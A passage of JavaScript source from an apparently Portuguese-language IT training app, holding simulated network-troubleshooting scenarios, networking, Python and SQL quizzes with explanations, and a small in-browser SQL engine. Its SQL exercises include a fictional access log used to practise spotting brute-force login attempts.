    ipconfigAll: 'Configuração de IP do Windows\n   Nome do host. . . . . . . : FIN-008\n   DHCP Habilitado . . . . . : Não (Manual)\n   Endereço IPv4 . . . . . . : 192.168.1.42\n   Gateway Padrão. . . . . . : 192.168.1.1\n   Servidores DNS. . . . . . : 192.168.1.250  <-- [SERVIDOR DNS INTERNO FORA DO AR]',
    pingGateway: true, pingInternetIp: true, pingDomain: false, nslookupOk: false
  },
  dhcp: {
    banner: 'Cenário C (Chamado #402): PC da Recepção está com "Rede não identificada / Sem internet".\nRode ipconfig e ping para diagnosticar!',
    ipconfig: 'Configuração de IP do Windows\n\nAdaptador Ethernet Ethernet0:\n   Endereço IPv4 de Config. Automática . : 169.254.88.19\n   Máscara de Sub-rede . . . . . . . . . : 255.255.0.0\n   Gateway Padrão. . . . . . . . . . . . :',
    ipconfigAll: 'Configuração de IP do Windows\n   Nome do host. . . . . . . : REC-002\n   DHCP Habilitado . . . . . : Sim\n   Endereço IPv4 Automático. : 169.254.88.19 (APIPA!)\n   Gateway Padrão. . . . . . : (vazio)\n   Servidor DHCP . . . . . . : (não localizado)',
    pingGateway: false, pingInternetIp: false, pingDomain: false, nslookupOk: false
  }
};

const REDES_QUIZ = [
  { q: '1) "ping 8.8.8.8" responde com 15ms, mas "ping google.com" falha. Qual é o problema?', opts: ['Cabo desconectado.', 'Falha de DNS (resolução de nomes).', 'Placa de rede queimada.', 'Falta de IP.'], ans: 1, explain: 'Se 8.8.8.8 responde, IP, Gateway e operadora estão OK! Só falhou traduzir o nome -> DNS.' },
  { q: '2) "ipconfig" mostra IP 169.254.88.19 e Gateway em branco. O que significa?', opts: ['IP público da operadora.', 'Vírus de rede.', 'IP APIPA: o Windows não recebeu IP do servidor DHCP.', 'DNS do Google fora.'], ans: 2, explain: '169.254.x.x (APIPA) é o sinal clássico de que o DHCP não respondeu.' },
  { q: '3) Para que serve o Gateway Padrão?', opts: ['Traduzir nomes de sites em IP.', 'É a senha do Wi-Fi.', 'É o endereço do roteador que serve como porta de saída da rede local (LAN) para a internet.', 'Aumentar velocidade do Wi-Fi.'], ans: 2, explain: 'O Gateway é o portão de saída da rede interna para redes externas.' },
  { q: '4) PC no Wi-Fi distante oscila em reuniões, e há cabo RJ-45 na mesa. Qual a recomendação?', opts: ['Usar cabo Ethernet (menor latência, sem interferência, conexão estável).', 'Mudar IP para 127.0.0.1.', 'Remover o Gateway.', 'Wi-Fi é sempre mais estável.'], ans: 0, explain: 'Cabo Ethernet entrega estabilidade e latência muito melhores que Wi-Fi.' },
  { q: '5) O comando "ping 127.0.0.1" testa o quê?', opts: ['Velocidade da operadora.', 'Se o Google está online.', 'A pilha TCP/IP do próprio computador (loopback).', 'Se o servidor DHCP está ligado.'], ans: 2, explain: '127.0.0.1 é loopback (localhost), testa a pilha de rede local.' },
  { q: '6) Qual comando mostra também servidores DNS, MAC e se o DHCP está habilitado?', opts: ['ping /dns', 'ipconfig /all', 'cd /network', 'mkdir dns'], ans: 1, explain: 'ipconfig /all exibe todas as informações completas dos adaptadores.' }
];

const PY_LESSON_QUIZZES = {
  1: { q: 'Teste de Mesa (3.1): Se o usuário digitar "5", o que imprime?\n\nx = input("Número: ")\nprint(x + x)', opts: ['10', '55', 'Erro', '5 + 5'], ans: 1, explain: 'Sem int(), input() retorna texto. "5" + "5" concatena e vira "55"!' },
  2: { q: 'Teste de Mesa (3.2): Com nota = 6, o que imprime?\n\nif nota >= 7:\n    print("A")\nelif nota >= 5:\n    print("B")\nelse:\n    print("C")', opts: ['A', 'B', 'C', 'B e C'], ans: 1, explain: 'Entra no elif (6 >= 5 é True), imprime "B" e pula o else.' },
  3: { q: 'Teste de Mesa (3.3): Qual valor final de total?\n\ntotal = 0\nfor i in range(1, 4):\n    total += i\nprint(total)', opts: ['10', '6', '4', '3'], ans: 1, explain: 'range(1, 4) gera 1, 2 e 3. Soma: 1 + 2 + 3 = 6.' },
  4: { q: 'Teste de Mesa (3.4): Qual a saída?\n\nitens = ["IP", "DNS", "DHCP", "Gateway"]\nprint(itens[1], itens[-1])', opts: ['IP Gateway', 'DNS Gateway', 'DNS DHCP', 'Erro'], ans: 1, explain: 'Índice 1 é o segundo elemento ("DNS") e -1 é o último ("Gateway").' },
  5: { q: 'Teste de Mesa (3.5): O que será impresso?\n\nch = {"id": 10, "status": "Aberto"}\nch["status"] = "Fechado"\nprint(ch["status"])', opts: ['Aberto', 'Fechado', 'id', 'Erro'], ans: 1, explain: 'Dicionários são mutáveis: o valor da chave "status" foi atualizado.' },
  6: { q: 'Teste de Mesa (3.6): Qual o valor de res?\n\ndef dobro(n):\n    print(n * 2)\n\nres = dobro(5)', opts: ['10', '5', 'None', 'Erro'], ans: 2, explain: 'A função usou print() em vez de return, então devolveu None!' },
  7: { q: 'Teste de Mesa (Cyber 3.8): O que "2026 | 1.2.3.4 | admin | FALHA".split(" | ")[1] retorna?', opts: ['"2026"', '"1.2.3.4"', '"admin"', '"FALHA"'], ans: 1, explain: 'split(" | ") transforma em lista de 4 itens. Índice 1 é o IP "1.2.3.4"!' },
  8: { q: 'Teste de Mesa (Cyber 3.9): Qual porta TCP é usada pelo acesso remoto seguro SSH e qual é usada pelo HTTPS?', opts: ['22 (SSH) e 443 (HTTPS)', '80 (SSH) e 21 (HTTPS)', '53 (SSH) e 3306 (HTTPS)', '3389 (SSH) e 80 (HTTPS)'], ans: 0, explain: 'Porta 22 = SSH, Porta 443 = HTTPS (e 80 = HTTP, 53 = DNS, 3389 = RDP).' }
};

const SIMULADO_GERAL = [
  { q: '[Redes] Um PC pinga 192.168.0.1 (Gateway), mas NÃO pinga 8.8.8.8. Onde está a falha mais provável?', opts: ['No cabo do PC até o roteador.', 'Na conexão do roteador para fora (link da operadora/WAN).', 'Apenas no servidor DNS.', 'Na placa de vídeo.'], ans: 1, explain: 'Chega no Gateway (LAN OK), mas não alcança nenhum IP externo -> operadora/WAN.' },
  { q: '[Redes] Qual serviço entrega automaticamente IP, Máscara, Gateway e DNS?', opts: ['DNS', 'HTTP', 'DHCP', 'SSH'], ans: 2, explain: 'DHCP (Recepcionista) distribui as configurações automaticamente.' },
  { q: '[Redes] No ipconfig apareceu 169.254.12.77. O que isso indica?', opts: ['Loopback OK.', 'APIPA — a máquina não recebeu resposta do servidor DHCP.', 'Site fora do ar.', 'Internet funcionando.'], ans: 1, explain: '169.254.x.x é APIPA (falha ao contatar DHCP).' },
  { q: '[Redes/Cyber] Qual porta padrão corresponde a DNS e qual corresponde a HTTPS?', opts: ['53 (DNS) e 443 (HTTPS)', '22 (DNS) e 80 (HTTPS)', '3389 (DNS) e 21 (HTTPS)', '80 (DNS) e 3306 (HTTPS)'], ans: 0, explain: 'DNS usa porta 53 e HTTPS usa porta 443.' },
  { q: '[SQL] Qual consulta retorna nome e cidade dos clientes de Curitiba?', opts: ["SELECT nome, cidade FROM clientes WHERE cidade == 'Curitiba';", "SELECT nome, cidade FROM clientes WHERE cidade = 'Curitiba';", "GET nome, cidade FROM clientes IF cidade = 'Curitiba';", "SELECT * WHERE cidade = 'Curitiba' FROM clientes;"], ans: 1, explain: 'SQL usa um único "=" no WHERE e SELECT antes de FROM.' },
  { q: '[SQL] Qual a ordem correta das cláusulas SQL?', opts: ['SELECT -> WHERE -> FROM -> ORDER BY', 'FROM -> SELECT -> ORDER BY -> WHERE', 'SELECT -> FROM -> INNER JOIN -> WHERE -> GROUP BY -> ORDER BY -> LIMIT', 'SELECT -> ORDER BY -> FROM -> WHERE'], ans: 2, explain: 'SELECT, FROM, JOIN, WHERE, GROUP BY, ORDER BY, LIMIT.' },
  { q: '[SQL/SOC] Para achar qual IP teve mais falhas de login na tabela logs_acesso, usamos:', opts: ['WHERE evento = \'LOGIN_FALHA\' GROUP BY ip ORDER BY COUNT(*) DESC', 'DELETE FROM logs_acesso', 'SELECT ip FROM clientes', 'ORDER BY ip ASC apenas'], ans: 0, explain: 'Filtra as falhas com WHERE, agrupa por ip com GROUP BY e ordena do maior para o menor!' },
  { q: '[SQL] Para juntar chamados.cliente_id com clientes.id usamos:', opts: ['INNER JOIN clientes ON chamados.cliente_id = clientes.id', 'MERGE TABLE clientes', 'ORDER BY cliente_id', 'WHERE IN clientes'], ans: 0, explain: 'INNER JOIN ... ON liga a Chave Estrangeira (FK) à Chave Primária (PK).' },
  { q: '[Python] Como ler uma idade convertida para inteiro?', opts: ['idade = input("Idade: ")', 'idade = int(input("Idade: "))', 'int idade = input()', 'idade = str(input())'], ans: 1, explain: 'Envolvendo input() com int(...).' },
  { q: '[Python] O que "for i in range(3):" gera?', opts: ['1, 2, 3', '0, 1, 2', '0, 1, 2, 3', '3, 2, 1'], ans: 1, explain: 'range(3) começa em 0 e para antes do 3.' },
  { q: '[Python/SOC] Qual o jeito seguro de abrir e ler um arquivo .log em Python?', opts: ['with open("acessos.log", "r") as f:', 'read("acessos.log")', 'import log.txt', 'print("acessos.log")'], ans: 0, explain: 'with open(...) fecha o arquivo automaticamente ao final do bloco.' },
  { q: '[Python] Qual a diferença entre print() e return numa função?', opts: ['Nenhuma.', 'return devolve o resultado para o programa usar em variáveis/ifs; print() só escreve texto na tela.', 'print() não funciona dentro de def.', 'return só aceita números.'], ans: 1, explain: 'return devolve o valor para quem chamou a função.' }
];

/* =========================================================================
   BANCO DE DADOS & MOTOR SQL (COM TABELA SOC logs_acesso)
   ========================================================================= */
const SQL_DB = {
  clientes: [
    { id: 1, nome: 'Ana Paula', cidade: 'Sao Paulo', plano: 'Empresarial' },
    { id: 2, nome: 'Bruno Souza', cidade: 'Curitiba', plano: 'Basico' },
    { id: 3, nome: 'Carla Lima', cidade: 'Sao Paulo', plano: 'Empresarial' },
    { id: 4, nome: 'Diego Alves', cidade: 'Belo Horizonte', plano: 'Basico' },
    { id: 5, nome: 'Eduarda Rocha', cidade: 'Curitiba', plano: 'Empresarial' },
    { id: 6, nome: 'Felipe Costa', cidade: 'Rio de Janeiro', plano: 'Basico' }
  ],
  tecnicos: [
    { id: 1, nome: 'Lucas N1', nivel: 'N1' },
    { id: 2, nome: 'Mariana N1', nivel: 'N1' },
    { id: 3, nome: 'Rafael N2', nivel: 'N2' }
  ],
  chamados: [
    { id: 101, cliente_id: 1, tecnico_id: 1, titulo: 'Sem DNS no financeiro', prioridade: 'Alta', status: 'Aberto', tempo_min: 45 },
    { id: 102, cliente_id: 2, tecnico_id: 2, titulo: 'Impressora offline', prioridade: 'Baixa', status: 'Fechado', tempo_min: 15 },
    { id: 103, cliente_id: 3, tecnico_id: 3, titulo: 'Queda de link WAN', prioridade: 'Alta', status: 'Aberto', tempo_min: 90 },
    { id: 104, cliente_id: 1, tecnico_id: 1, titulo: 'Wi-Fi oscilando na sala 3', prioridade: 'Media', status: 'Fechado', tempo_min: 30 },
    { id: 105, cliente_id: 4, tecnico_id: 2, titulo: 'IP 169.254 falha DHCP', prioridade: 'Alta', status: 'Aberto', tempo_min: 50 },
    { id: 106, cliente_id: 5, tecnico_id: 1, titulo: 'Reset de senha ERP', prioridade: 'Baixa', status: 'Fechado', tempo_min: 10 },
    { id: 107, cliente_id: 2, tecnico_id: 3, titulo: 'Erro DNS no servidor web', prioridade: 'Alta', status: 'Fechado', tempo_min: 65 },
    { id: 108, cliente_id: 6, tecnico_id: 2, titulo: 'Cabo de rede com mau contato', prioridade: 'Media', status: 'Aberto', tempo_min: 25 }
  ],
  logs_acesso: [
    { id: 1,  ip: '192.168.1.15',  usuario: 'ana.paula',     evento: 'LOGIN_OK',    horario: '08:11:02' },
    { id: 2,  ip: '185.220.101.4', usuario: 'admin',         evento: 'LOGIN_FALHA', horario: '08:12:44' },
    { id: 3,  ip: '185.220.101.4', usuario: 'admin',         evento: 'LOGIN_FALHA', horario: '08:12:46' },
    { id: 4,  ip: '185.220.101.4', usuario: 'root',          evento: 'LOGIN_FALHA', horario: '08:12:48' },
    { id: 5,  ip: '185.220.101.4', usuario: 'suporte',       evento: 'LOGIN_FALHA', horario: '08:12:51' },
    { id: 6,  ip: '185.220.101.4', usuario: 'admin',         evento: 'LOGIN_FALHA', horario: '08:12:54' },
    { id: 7,  ip: '192.168.1.22',  usuario: 'bruno.souza',   evento: 'LOGIN_OK',    horario: '08:15:10' },
    { id: 8,  ip: '45.133.1.99',   usuario: 'root',          evento: 'LOGIN_FALHA', horario: '08:17:03' },
    { id: 9,  ip: '45.133.1.99',   usuario: 'root',          evento: 'LOGIN_FALHA', horario: '08:17:09' },
    { id: 10, ip: '192.168.1.30',  usuario: 'carla.lima',    evento: 'LOGIN_FALHA', horario: '08:19:40' },
    { id: 11, ip: '192.168.1.30',  usuario: 'carla.lima',    evento: 'LOGIN_OK',    horario: '08:20:01' },
    { id: 12, ip: '45.133.1.99',   usuario: 'admin',         evento: 'LOGIN_FALHA', horario: '08:24:00' }
  ]
};

const SQL_CHALLENGES = [
  { id: 1,  soc: false, title: '1. SELECT básico',       prompt: 'Liste <strong>todas as colunas</strong> de todos os clientes.', hint: 'Use SELECT * FROM clientes;', solution: 'SELECT * FROM clientes;', ordered: false },
  { id: 2,  soc: false, title: '2. Colunas específicas', prompt: 'Mostre apenas <code>nome</code> e <code>cidade</code> da tabela <code>clientes</code>.', hint: 'SELECT nome, cidade FROM clientes;', solution: 'SELECT nome, cidade FROM clientes;', ordered: false },
  { id: 3,  soc: false, title: '3. Filtro WHERE',        prompt: "Liste <code>id</code>, <code>titulo</code> e <code>status</code> dos chamados com <code>status = 'Aberto'</code>.", hint: "Use WHERE status = 'Aberto'", solution: "SELECT id, titulo, status FROM chamados WHERE status = 'Aberto';", ordered: false },
  { id: 4,  soc: false, title: '4. WHERE + AND',         prompt: "Mostre <code>titulo</code>, <code>prioridade</code> e <code>tempo_min</code> dos chamados com <code>prioridade = 'Alta'</code> E <code>tempo_min >= 50</code>.", hint: "WHERE prioridade = 'Alta' AND tempo_min >= 50", solution: "SELECT titulo, prioridade, tempo_min FROM chamados WHERE prioridade = 'Alta' AND tempo_min >= 50;", ordered: false },
  { id: 5,  soc: false, title: '5. Busca LIKE',          prompt: 'Encontre <code>id</code> e <code>titulo</code> dos chamados cujo título contém a palavra <code>DNS</code>.', hint: "WHERE titulo LIKE '%DNS%'", solution: "SELECT id, titulo FROM chamados WHERE titulo LIKE '%DNS%';", ordered: false },
  { id: 6,  soc: false, title: '6. ORDER + LIMIT',       prompt: 'Liste <code>titulo</code> e <code>tempo_min</code> dos <strong>3 chamados mais demorados</strong> (maior primeiro).', hint: 'ORDER BY tempo_min DESC LIMIT 3', solution: 'SELECT titulo, tempo_min FROM chamados ORDER BY tempo_min DESC LIMIT 3;', ordered: true },
  { id: 7,  soc: false, title: '7. Primeiro INNER JOIN', prompt: 'Junte <code>chamados</code> com <code>clientes</code> e mostre <code>ch.id</code>, <code>ch.titulo</code> e <code>c.nome AS cliente</code>.', hint: 'FROM chamados ch INNER JOIN clientes c ON ch.cliente_id = c.id', solution: 'SELECT ch.id, ch.titulo, c.nome AS cliente FROM chamados ch INNER JOIN clientes c ON ch.cliente_id = c.id;', ordered: false },
  { id: 8,  soc: false, title: '8. JOIN + WHERE + ORDER',prompt: 'Mostre <code>ch.titulo</code>, <code>c.nome AS cliente</code> e <code>ch.tempo_min</code> dos chamados <strong>Abertos</strong>, ordenados do maior <code>tempo_min</code> para o menor.', hint: "INNER JOIN clientes ... WHERE ch.status = 'Aberto' ORDER BY ch.tempo_min DESC", solution: "SELECT ch.titulo, c.nome AS cliente, ch.tempo_min FROM chamados ch INNER JOIN clientes c ON ch.cliente_id = c.id WHERE ch.status = 'Aberto' ORDER BY ch.tempo_min DESC;", ordered: true },
  { id: 9,  soc: false, title: '9. JOIN duplo (3 tabs)', prompt: "Junte <code>chamados</code>, <code>clientes</code> e <code>tecnicos</code> para mostrar <code>ch.id</code>, <code>c.nome AS cliente</code>, <code>t.nome AS tecnico</code> e <code>ch.status</code> dos clientes do plano <code>'Empresarial'</code>.", hint: "Encadeie dois INNER JOINs e filtre WHERE c.plano = 'Empresarial'", solution: "SELECT ch.id, c.nome AS cliente, t.nome AS tecnico, ch.status FROM chamados ch INNER JOIN clientes c ON ch.cliente_id = c.id INNER JOIN tecnicos t ON ch.tecnico_id = t.id WHERE c.plano = 'Empresarial';", ordered: false },
  { id: 10, soc: false, title: '10. COUNT + GROUP BY',   prompt: 'Conte quantos chamados existem por <code>status</code>, retornando <code>status</code> e <code>total</code> (use <code>COUNT(*) AS total</code>).', hint: 'SELECT status, COUNT(*) AS total FROM chamados GROUP BY status;', solution: 'SELECT status, COUNT(*) AS total FROM chamados GROUP BY status;', ordered: false },
  { id: 11, soc: true,  title: '🕵️ 11. SOC: Logs Falha', prompt: "<strong>Missão SOC #1:</strong> Na tabela <code>logs_acesso</code>, liste <code>ip</code>, <code>usuario</code> e <code>horario</code> de todos os registros onde <code>evento = 'LOGIN_FALHA'</code>.", hint: "SELECT ip, usuario, horario FROM logs_acesso WHERE evento = 'LOGIN_FALHA';", solution: "SELECT ip, usuario, horario FROM logs_acesso WHERE evento = 'LOGIN_FALHA';", ordered: false },
  { id: 12, soc: true,  title: '🕵️ 12. SOC: Brute Force', prompt: "<strong>Missão SOC #2 (Caçando o Invasor!):</strong> Na tabela <code>logs_acesso</code>, filtre <code>evento = 'LOGIN_FALHA'</code>, agrupe por <code>ip</code>, conte como <code>COUNT(*) AS tentativas</code> e ordene por <code>tentativas DESC</code> para revelar quem está atacando o servidor!", hint: "SELECT ip, COUNT(*) AS tentativas FROM logs_acesso WHERE evento = 'LOGIN_FALHA' GROUP BY ip ORDER BY tentativas DESC;", solution: "SELECT ip, COUNT(*) AS tentativas FROM logs_acesso WHERE evento = 'LOGIN_FALHA' GROUP BY ip ORDER BY tentativas DESC;", ordered: true }
];

function splitTopLevel(str, delimiter = ',') {
  const parts = [];
  let cur = '', inStr = null, depth = 0;
  for (let i = 0; i < str.length; i++) {
    const ch = str[i];
    if (inStr) { cur += ch; if (ch === inStr && str[i - 1] !== '\\') inStr = null; }
    else if (ch === "'" || ch === '"') { inStr = ch; cur += ch; }
    else if (ch === '(') { depth++; cur += ch; }
    else if (ch === ')') { depth--; cur += ch; }
    else if (ch === delimiter && depth === 0) { parts.push(cur.trim()); cur = ''; }
    else cur += ch;
  }
  if (cur.trim()) parts.push(cur.trim());
  return parts;
}

function tokenizeWhere(expr) {
  const tokens = [];
  let i = 0;
  while (i < expr.length) {
    if (/\s/.test(expr[i])) { i++; continue; }
    if ('(),'.includes(expr[i])) { tokens.push({ type: 'PUNC', val: expr[i++] }); continue; }
    if (expr[i] === "'" || expr[i] === '"') {
      const q = expr[i++]; let s = '';
      while (i < expr.length && expr[i] !== q) s += expr[i++];
      i++; tokens.push({ type: 'STR', val: s }); continue;
    }
    const two = expr.slice(i, i + 2);
    if (['>=', '<=', '!=', '<>'].includes(two)) {
      tokens.push({ type: 'OP', val: two === '<>' ? '!=' : two }); i += 2; continue;
    }
    if (['=', '>', '<'].includes(expr[i])) { tokens.push({ type: 'OP', val: expr[i++] }); continue; }
    if (/[0-9]/.test(expr[i]) || (expr[i] === '-' && /[0-9]/.test(expr[i + 1]))) {
      let num = expr[i++];
      while (i < expr.length && /[0-9.]/.test(expr[i])) num += expr[i++];
      tokens.push({ type: 'NUM', val: Number(num) }); continue;
    }
    if (/[a-zA-Z_]/.test(expr[i])) {
      let id = '';
      while (i < expr.length && /[a-zA-Z0-9_.*]/.test(expr[i])) id += expr[i++];
      const up = id.toUpperCase();
      if (['AND', 'OR', 'NOT', 'LIKE', 'IN', 'IS', 'NULL'].includes(up)) tokens.push({ type: 'KW', val: up });
      else tokens.push({ type: 'ID', val: id });
      continue;
    }
    throw new Error(`Caractere inesperado no WHERE: "${expr[i]}"`);
  }
  return tokens;
}

function resolveField(row, ident) {
  const key = ident.trim();
  if (key in row) return row[key];
  const lower = key.toLowerCase();
  for (const k of Object.keys(row)) if (k.toLowerCase() === lower) return row[k];
  if (!key.includes('.')) {
    const matches = Object.keys(row).filter(k => k.toLowerCase().endsWith('.' + lower));
    if (matches.length === 1) return row[matches[0]];
    if (matches.length > 1) throw new Error(`Coluna "${key}" é ambígua. Use apelido (ex: ch.${key}).`);
  }
  throw new Error(`Coluna "${key}" não encontrada.`);
}

function evalWhere(expr, row) {
  const tokens = tokenizeWhere(expr);
  let pos = 0;
  const peek = () => tokens[pos];
  const consume = () => tokens[pos++];

  function parseOr() {
    let left = parseAnd();
    while (peek() && peek().type === 'KW' && peek().val === 'OR') {
      consume();
      const right = parseAnd();
      left = Boolean(left || right);
    }
    return left;
  }
  function parseAnd() {
    let left = parseNot();
    while (peek() && peek().type === 'KW' && peek().val === 'AND') {
      consume();
      const right = parseNot();
      left = Boolean(left && right);
    }
    return left;
  }
  function parseNot() {
    if (peek() && peek().type === 'KW' && peek().val === 'NOT') { consume(); return !parseNot(); }
    return parsePrimary();
  }
  function parseVal() {
    const t = consume();
    if (!t) throw new Error('Expressão WHERE incompleta.');
    if (t.type === 'STR' || t.type === 'NUM') return t.val;
    if (t.type === 'KW' && t.val === 'NULL') return null;
    if (t.type === 'ID') return resolveField(row, t.val);
    throw new Error(`Valor inesperado no WHERE: ${t.val}`);
  }
  function parsePrimary() {
    if (peek() && peek().type === 'PUNC' && peek().val === '(') {
      consume(); const val = parseOr();
      if (!peek() || peek().val !== ')') throw new Error('Faltou fechar ")" no WHERE.');
      consume(); return val;
    }
    const left = parseVal();
    const next = peek();
    if (!next) return Boolean(left);
    if (next.type === 'KW' && next.val === 'IS') {
      consume(); let neg = false;
      if (peek() && peek().type === 'KW' && peek().val === 'NOT') { consume(); neg = true; }
      if (!peek() || peek().val !== 'NULL') throw new Error('Esperado NULL após IS.');
      consume(); return neg ? left != null : left == null;
    }
    if (next.type === 'KW' && next.val === 'IN') {
      consume(); if (!peek() || peek().val !== '(') throw new Error('Esperado "(" após IN.'); consume();
      const list = [];
      while (peek() && peek().val !== ')') { list.push(parseVal()); if (peek() && peek().val === ',') consume(); }
      if (!peek() || peek().val !== ')') throw new Error('Faltou ")" no IN.'); consume();
      return list.some(v => String(v).toLowerCase() === String(left).toLowerCase());
    }
    if (next.type === 'KW' && next.val === 'LIKE') {
      consume(); const pattern = String(parseVal());
      const escaped = pattern.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').replace(/%/g, '.*').replace(/_/g, '.');
      return new RegExp('^' + escaped + '$', 'i').test(String(left ?? ''));
    }
    if (next.type === 'OP') {
      const op = consume().val; const right = parseVal();
      const eq = (a, b) => (typeof a === 'string' && typeof b === 'string') ? a.toLowerCase() === b.toLowerCase() : a == b;
      if (op === '=') return eq(left, right);
      if (op === '!=') return !eq(left, right);
      if (op === '>') return Number(left) > Number(right);
      if (op === '<') return Number(left) < Number(right);
      if (op === '>=') return Number(left) >= Number(right);
      if (op === '<=') return Number(left) <= Number(right);
    }
    throw new Error(`Operador inválido perto de "${next.val}".`);
  }
  const res = parseOr();
  if (pos < tokens.length) throw new Error(`Trecho extra inesperado no WHERE perto de "${tokens[pos].val}".`);
  return res;
}

function executeSQL(rawSql) {
  let sql = rawSql.replace(/--[^\n]*/g, ' ').replace(/\s+/g, ' ').trim().replace(/;+$/, '').trim();
  if (!sql) throw new Error('Digite uma consulta SQL antes de executar.');
  if (!/^SELECT\b/i.test(sql)) throw new Error('Este laboratório aceita consultas começando com SELECT.');

  const clauseRe = /\b(SELECT|FROM|WHERE|GROUP\s+BY|ORDER\s+BY|LIMIT)\b/gi;
  let inStr = null;
  const cleanScan = sql.split('').map(ch => {
    if (inStr) { if (ch === inStr) inStr = null; return ' '; }
    if (ch === "'" || ch === '"') { inStr = ch; return ' '; }
    return ch;
  }).join('');

  const matches = [];
  let m;
  while ((m = clauseRe.exec(cleanScan)) !== null) {
    matches.push({ kw: m[1].toUpperCase().replace(/\s+/g, ' '), idx: m.index, len: m[0].length });
  }
  const sections = {};
  for (let i = 0; i < matches.length; i++) {
    const start = matches[i].idx + matches[i].len;
    const end = i + 1 < matches.length ? matches[i + 1].idx : sql.length;
    sections[matches[i].kw] = sql.slice(start, end).trim();
  }
  if (!sections['SELECT'] || !sections['FROM']) throw new Error('Sua consulta precisa ter SELECT ... FROM tabela.');

  function parseTableSpec(spec) {
    const parts = spec.trim().split(/\s+/);
    const tableName = parts[0].toLowerCase();
    if (!SQL_DB[tableName]) throw new Error(`Tabela "${parts[0]}" não existe. Use: clientes, tecnicos, chamados ou logs_acesso.`);
    let alias = tableName;
    if (parts.length === 2) alias = parts[1].toLowerCase();
    else if (parts.length === 3 && parts[1].toUpperCase() === 'AS') alias = parts[2].toLowerCase();
    return { tableName, alias };
  }

  const joinParts = sections['FROM'].split(/\b(?:INNER\s+JOIN|JOIN)\b/i);
  const base = parseTableSpec(joinParts[0]);
  const tableMeta = [base];
  let rows = SQL_DB[base.tableName].map(r => {
    const o = {};
    for (const [k, v] of Object.entries(r)) o[`${base.alias}.${k}`] = v;
    return o;
  });

  for (let j = 1; j < joinParts.length; j++) {
    const onSplit = joinParts[j].split(/\bON\b/i);
    if (onSplit.length !== 2) throw new Error('Todo INNER JOIN precisa de uma condição ON.');
    const jt = parseTableSpec(onSplit[0]);
    const onCond = onSplit[1].trim();
    tableMeta.push(jt);
    const joined = [];
    for (const lr of rows) {
      for (const rr of SQL_DB[jt.tableName]) {
        const comb = { ...lr };
        for (const [k, v] of Object.entries(rr)) comb[`${jt.alias}.${k}`] = v;
        if (evalWhere(onCond, comb)) joined.push(comb);
      }
    }
    rows = joined;
  }

  if (sections['WHERE']) rows = rows.filter(r => evalWhere(sections['WHERE'], r));

  let selectRaw = sections['SELECT'];
  let isDistinct = false;
  if (/^DISTINCT\b/i.test(selectRaw)) { isDistinct = true; selectRaw = selectRaw.replace(/^DISTINCT\b/i, '').trim(); }

  const selectItems = splitTopLevel(selectRaw, ',').map(item => {
    const asM = item.match(/^(.+?)\s+AS\s+([a-zA-Z_][a-zA-Z0-9_]*)$/i);
    if (asM) return { expr: asM[1].trim(), alias: asM[2].trim() };
    const imp = item.match(/^([a-zA-Z_][a-zA-Z0-9_.]*)\s+([a-zA-Z_][a-zA-Z0-9_]*)$/);
    if (imp) return { expr: imp[1].trim(), alias: imp[2].trim() };
    return { expr: item.trim(), alias: null };
  });

  const aggRe = /^(COUNT|SUM|AVG|MIN|MAX)\s*\(\s*(.+?)\s*\)$/i;
  const hasAgg = selectItems.some(s => aggRe.test(s.expr));
  const groupByCols = sections['GROUP BY'] ? splitTopLevel(sections['GROUP BY'], ',') : null;

  let resultRows = [], columns = [];
  if (hasAgg || groupByCols) {
    const groups = new Map();
    if (groupByCols) {
      for (const r of rows) {
        const gKey = JSON.stringify(groupByCols.map(c => resolveField(r, c)));
        if (!groups.has(gKey)) groups.set(gKey, []);
        groups.get(gKey).push(r);
      }
    } else groups.set('__ALL__', rows);

    for (const [, gRows] of groups) {
      const out = {};
      for (const item of selectItems) {
        const am = item.expr.match(aggRe);
        if (am) {
          const fn = am[1].toUpperCase(), arg = am[2].trim();
          const colName = item.alias || item.expr;
          if (fn === 'COUNT') out[colName] = arg === '*' ? gRows.length : gRows.filter(r => resolveField(r, arg) != null).length;
          else {
            const nums = gRows.map(r => Number(resolveField(r, arg))).filter(n => !Number.isNaN(n));
            if (fn === 'SUM') out[colName] = nums.reduce((a, b) => a + b, 0);
            if (fn === 'AVG') out[colName] = nums.length ? Number((nums.reduce((a, b) => a + b, 0) / nums.length).toFixed(2)) : 0;
            if (fn === 'MIN') out[colName] = nums.length ? Math.min(...nums) : null;
            if (fn === 'MAX') out[colName] = nums.length ? Math.max(...nums) : null;
          }
        } else {
          const colName = item.alias || (item.expr.includes('.') ? item.expr.split('.')[1] : item.expr);
          out[colName] = gRows.length ? resolveField(gRows[0], item.expr) : null;
        }
      }
      resultRows.push(out);
    }
    columns = selectItems.map(item => item.alias || (aggRe.test(item.expr) ? item.expr : (item.expr.includes('.') ? item.expr.split('.')[1] : item.expr)));
  } else {
    for (const r of rows) {
      const out = {}, rowCols = [];
      for (const item of selectItems) {
        if (item.expr === '*') {
          for (const tm of tableMeta) {
            for (const key of Object.keys(SQL_DB[tm.tableName][0])) {
              const outName = tableMeta.length > 1 ? `${tm.alias}.${key}` : key;
              out[outName] = r[`${tm.alias}.${key}`]; rowCols.push(outName);
            }
          }
        } else if (item.expr.endsWith('.*')) {
          const pref = item.expr.slice(0, -2).toLowerCase();
          const tm = tableMeta.find(t => t.alias === pref || t.tableName === pref);
          if (!tm) throw new Error(`Tabela/apelido "${pref}" não encontrado.`);
          for (const key of Object.keys(SQL_DB[tm.tableName][0])) { out[key] = r[`${tm.alias}.${key}`]; rowCols.push(key); }
        } else {
          const outName = item.alias || (item.expr.includes('.') ? item.expr.split('.')[1] : item.expr);
          out[outName] = resolveField(r, item.expr); rowCols.push(outName);
        }
      }
      if (!columns.length) columns = rowCols;
      out.__raw = r;
      resultRows.push(out);
    }
    if (!resultRows.length) {
      for (const item of selectItems) {
        if (item.expr === '*') {
          for (const tm of tableMeta) for (const key of Object.keys(SQL_DB[tm.tableName][0])) columns.push(tableMeta.length > 1 ? `${tm.alias}.${key}` : key);
        } else columns.push(item.alias || (item.expr.includes('.') ? item.expr.split('.')[1] : item.expr));
      }
    }
  }

  if (isDistinct) {
    const seen = new Set();
    resultRows = resultRows.filter(r => {
      const sig = JSON.stringify(columns.map(c => r[c]));
      if (seen.has(sig)) return false;
      seen.add(sig); return true;
    });
  }

  if (sections['ORDER BY']) {
    const orderSpecs = splitTopLevel(sections['ORDER BY'], ',').map(spec => {
      const parts = spec.trim().split(/\s+/);
      const dir = (parts[1] && parts[1].toUpperCase() === 'DESC') ? -1 : 1;
      return { field: parts[0], dir };
    });
    resultRows.sort((a, b) => {
      for (const os of orderSpecs) {
